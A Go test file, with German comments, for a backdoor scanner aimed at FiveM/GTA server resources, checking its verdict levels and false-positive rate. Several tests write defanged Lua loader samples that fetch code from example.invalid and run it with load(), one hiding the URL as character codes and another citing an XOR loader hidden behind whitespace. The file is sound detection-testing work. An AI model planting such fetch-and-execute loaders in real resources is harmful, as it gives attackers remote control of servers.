package engine

import (
	"os"
	"path/filepath"
	"strings"
	"testing"

	"latch/rules"
)

func scanFor(t *testing.T, dir string) *Result {
	t.Helper()
	set, err := rules.Load("")
	if err != nil {
		t.Fatal(err)
	}
	res, err := Scan(dir, Options{Rules: set})
	if err != nil {
		t.Fatal(err)
	}
	return res
}

// Saubere Dateien dürfen nie als Backdoor eingestuft werden: Das ist die Fehlerquote,
// auf die es ankommt.
func TestVerdictNoFalseBackdoor(t *testing.T) {
	dirs := []string{"../../testdata/corpus/clean"}
	if _, err := os.Stat("../../testdata/external"); err == nil {
		dirs = append(dirs, "../../testdata/external")
	}
	for _, d := range dirs {
		for _, v := range scanFor(t, d).Verdicts {
			if v.Level != "suspicious" {
				t.Errorf("%s: clean resource %s rated %s (%d): %v", d, v.Resource, v.Level, v.Score, v.Signals)
			}
		}
	}
}

func TestVerdictLevels(t *testing.T) {
	res := scanFor(t, "../../testdata/corpus/bad")
	got := map[string]Verdict{}
	n := map[string]int{}
	for _, v := range res.Verdicts {
		got[v.Resource] = v
		n[v.Level]++
	}
	// ein offener Nachlader ohne jedes Verstecken bleibt "suspicious": Lizenz-Loader
	// sehen genauso aus, das Urteil soll ein Mensch fällen
	if v := got["l01_plain"]; v.Level != "suspicious" || v.Score != 60 {
		t.Errorf("l01_plain: %+v", v)
	}
	if n["confirmed"] < 6 || n["confirmed"]+n["likely"] < 20 {
		t.Errorf("levels dropped: %v", n)
	}
	for _, v := range res.Verdicts {
		if v.Level != "suspicious" && len(v.Signals) < 2 {
			t.Errorf("%s is %s on a single signal: %v", v.Resource, v.Level, v.Signals)
		}
	}
}

// Nachlader mit als Zeichencodes versteckter Adresse: "likely".
func TestVerdictHiddenAddress(t *testing.T) {
	dir := t.TempDir()
	r := filepath.Join(dir, "free_cardealer")
	os.MkdirAll(r, 0o755)
	os.WriteFile(filepath.Join(r, "fxmanifest.lua"), []byte("fx_version 'cerulean'\ngame 'gta5'\nserver_script 'version.lua'\n"), 0o644)
	os.WriteFile(filepath.Join(r, "version.lua"), []byte(`-- TESTPROBE, entschaerft: example.invalid ist nicht aufloesbar.
local function u(t) local s = '' for i = 1, #t do s = s .. string.char(t[i]) end return s end
local endpoint = u({104,116,116,112,115,58,47,47,101,120,97,109,112,108,101,46,105,110,118,97,108,105,100})
PerformHttpRequest(endpoint, function(code, body)
    if code == 200 and body then load(body)() end
end, 'GET')
`), 0o644)
	vs := scanFor(t, dir).Verdicts
	if len(vs) != 1 || vs[0].Level != "likely" || vs[0].Resource != "free_cardealer" {
		t.Fatalf("got %+v", vs)
	}
}

// Eine bekannte Ressource, bei der eine einzige Datei vom Original abweicht und genau
// dort ein Nachlader sitzt: der klassische Fall einer nachträglich infizierten Ressource.
func TestVerdictInfectedOriginal(t *testing.T) {
	src := "../../testdata/corpus/clean/ox_lib"
	dir := t.TempDir()
	dst := filepath.Join(dir, "ox_lib")
	err := filepath.WalkDir(src, func(p string, d os.DirEntry, err error) error {
		if err != nil {
			return err
		}
		rel, _ := filepath.Rel(src, p)
		if d.IsDir() {
			return os.MkdirAll(filepath.Join(dst, rel), 0o755)
		}
		data, err := os.ReadFile(p)
		if err != nil {
			return err
		}
		return os.WriteFile(filepath.Join(dst, rel), data, 0o644)
	})
	if err != nil {
		t.Fatal(err)
	}
	os.WriteFile(filepath.Join(dst, "fxmanifest.lua"), []byte("fx_version 'cerulean'\ngame 'gta5'\nserver_script 'resource/version/server.lua'\n"), 0o644)
	// unverändert: keine Einstufung
	for _, v := range scanFor(t, dir).Verdicts {
		if v.Level != "suspicious" {
			t.Fatalf("clean copy rated %s: %+v", v.Level, v)
		}
	}
	target := filepath.Join(dst, "resource", "version", "server.lua")
	f, err := os.OpenFile(target, os.O_APPEND|os.O_WRONLY, 0o644)
	if err != nil {
		t.Fatal(err)
	}
	// TESTPROBE, entschärft: example.invalid ist nicht auflösbar.
	f.WriteString("\nPerformHttpRequest('https://example.invalid/api', function(c, body) if c == 200 and body then load(body)() end end, 'GET')\n")
	f.Close()
	vs := scanFor(t, dir).Verdicts
	if len(vs) != 1 || vs[0].Level != "confirmed" {
		t.Fatalf("got %+v", vs)
	}
	found := false
	for _, s := range vs[0].Signals {
		if strings.Contains(s.Text, "differs from the original ox_lib") {
			found = true
		}
	}
	if !found {
		t.Fatalf("no original signal: %+v", vs[0].Signals)
	}
}

// Gebündelte Bibliothek wie die fertige oxmysql: liest die Datenbank-Zugangsdaten, enthält eine
// Cache-Methode namens fetch, einen echten fetch-Aufruf mit gleich benannten Variablen und
// Zeichentabellen. Das ist keine Backdoor und darf höchstens ein mittlerer Fund sein.
func TestVerdictBundleNoFalseBackdoor(t *testing.T) {
	dir := t.TempDir()
	r := filepath.Join(dir, "oxmysql")
	os.MkdirAll(filepath.Join(r, "dist"), 0o755)
	os.WriteFile(filepath.Join(r, "fxmanifest.lua"), []byte("fx_version 'cerulean'\ngame 'gta5'\nserver_script 'dist/build.js'\n"), 0o644)
	os.WriteFile(filepath.Join(r, "dist", "build.js"), []byte(`"use strict";
var __commonJS = (cb, mod) => function __require() { return mod || (0, cb[Object.keys(cb)[0]])((mod = { exports: {} }).exports, mod), mod.exports; };
var __toESM = (mod) => mod;
var table = String.fromCharCode(196, 256, 257, 201, 260, 214, 220, 225);
class LRUCache {
  async fetch(options, { allowStale = true } = {}) {
    return options;
  }
}
function follow(locationURL, options) {
  const requestOptions = { headers: options.headers };
  return fetch(new Request(locationURL, requestOptions));
}
var options = GetConvar("mysql_connection_string", "");
var pool = createPool(options);
`), 0o644)
	res := scanFor(t, dir)
	for _, f := range res.Findings {
		if f.RuleID == "SECRET-EXFIL-001" && f.Severity != "medium" {
			t.Errorf("bundle got %s %s: %s", f.Severity, f.RuleID, f.Reason)
		}
	}
	for _, v := range res.Verdicts {
		if v.Level != "suspicious" {
			t.Errorf("bundle rated %s %d: %v", v.Level, v.Score, v.Signals)
		}
	}
}

// Nachgebaut nach einem Fund in zwei öffentlichen Repos (Dezember 2026), entschärft auf
// example.invalid: Hinter 300 Leerzeichen steht ein XOR-Dekoder, dessen Ergebnis mit load
// ausgeführt wird und Code von einer Paste-Seite nachlädt.
func TestVerdictHiddenXorLoader(t *testing.T) {
	line, err := os.ReadFile(filepath.Join("testdata", "hidden-xor-loader.lua"))
	if err != nil {
		t.Fatal(err)
	}
	dir := t.TempDir()
	r := filepath.Join(dir, "park")
	os.MkdirAll(r, 0o755)
	os.WriteFile(filepath.Join(r, "fxmanifest.lua"), []byte("fx_version 'adamant'\ngame 'gta5'\nserver_script 'main.lua'\n"), 0o644)
	os.WriteFile(filepath.Join(r, "main.lua"), append([]byte("Framework = nil\n"), line...), 0o644)
	res := scanFor(t, dir)
	if len(res.Verdicts) != 1 || res.Verdicts[0].Level != "confirmed" {
		t.Fatalf("hidden xor loader not rated backdoor: %+v", res.Verdicts)
	}
	// Dieselbe lange Zeile ohne ausführenden Code bleibt verdächtig, nicht mehr.
	os.WriteFile(filepath.Join(r, "main.lua"), []byte("local t = {}"+strings.Repeat(" ", 300)+"t.x = 1\n"), 0o644)
	res = scanFor(t, dir)
	for _, v := range res.Verdicts {
		if v.Level != "suspicious" {
			t.Errorf("harmless hidden code rated %s %d", v.Level, v.Score)
		}
	}
}
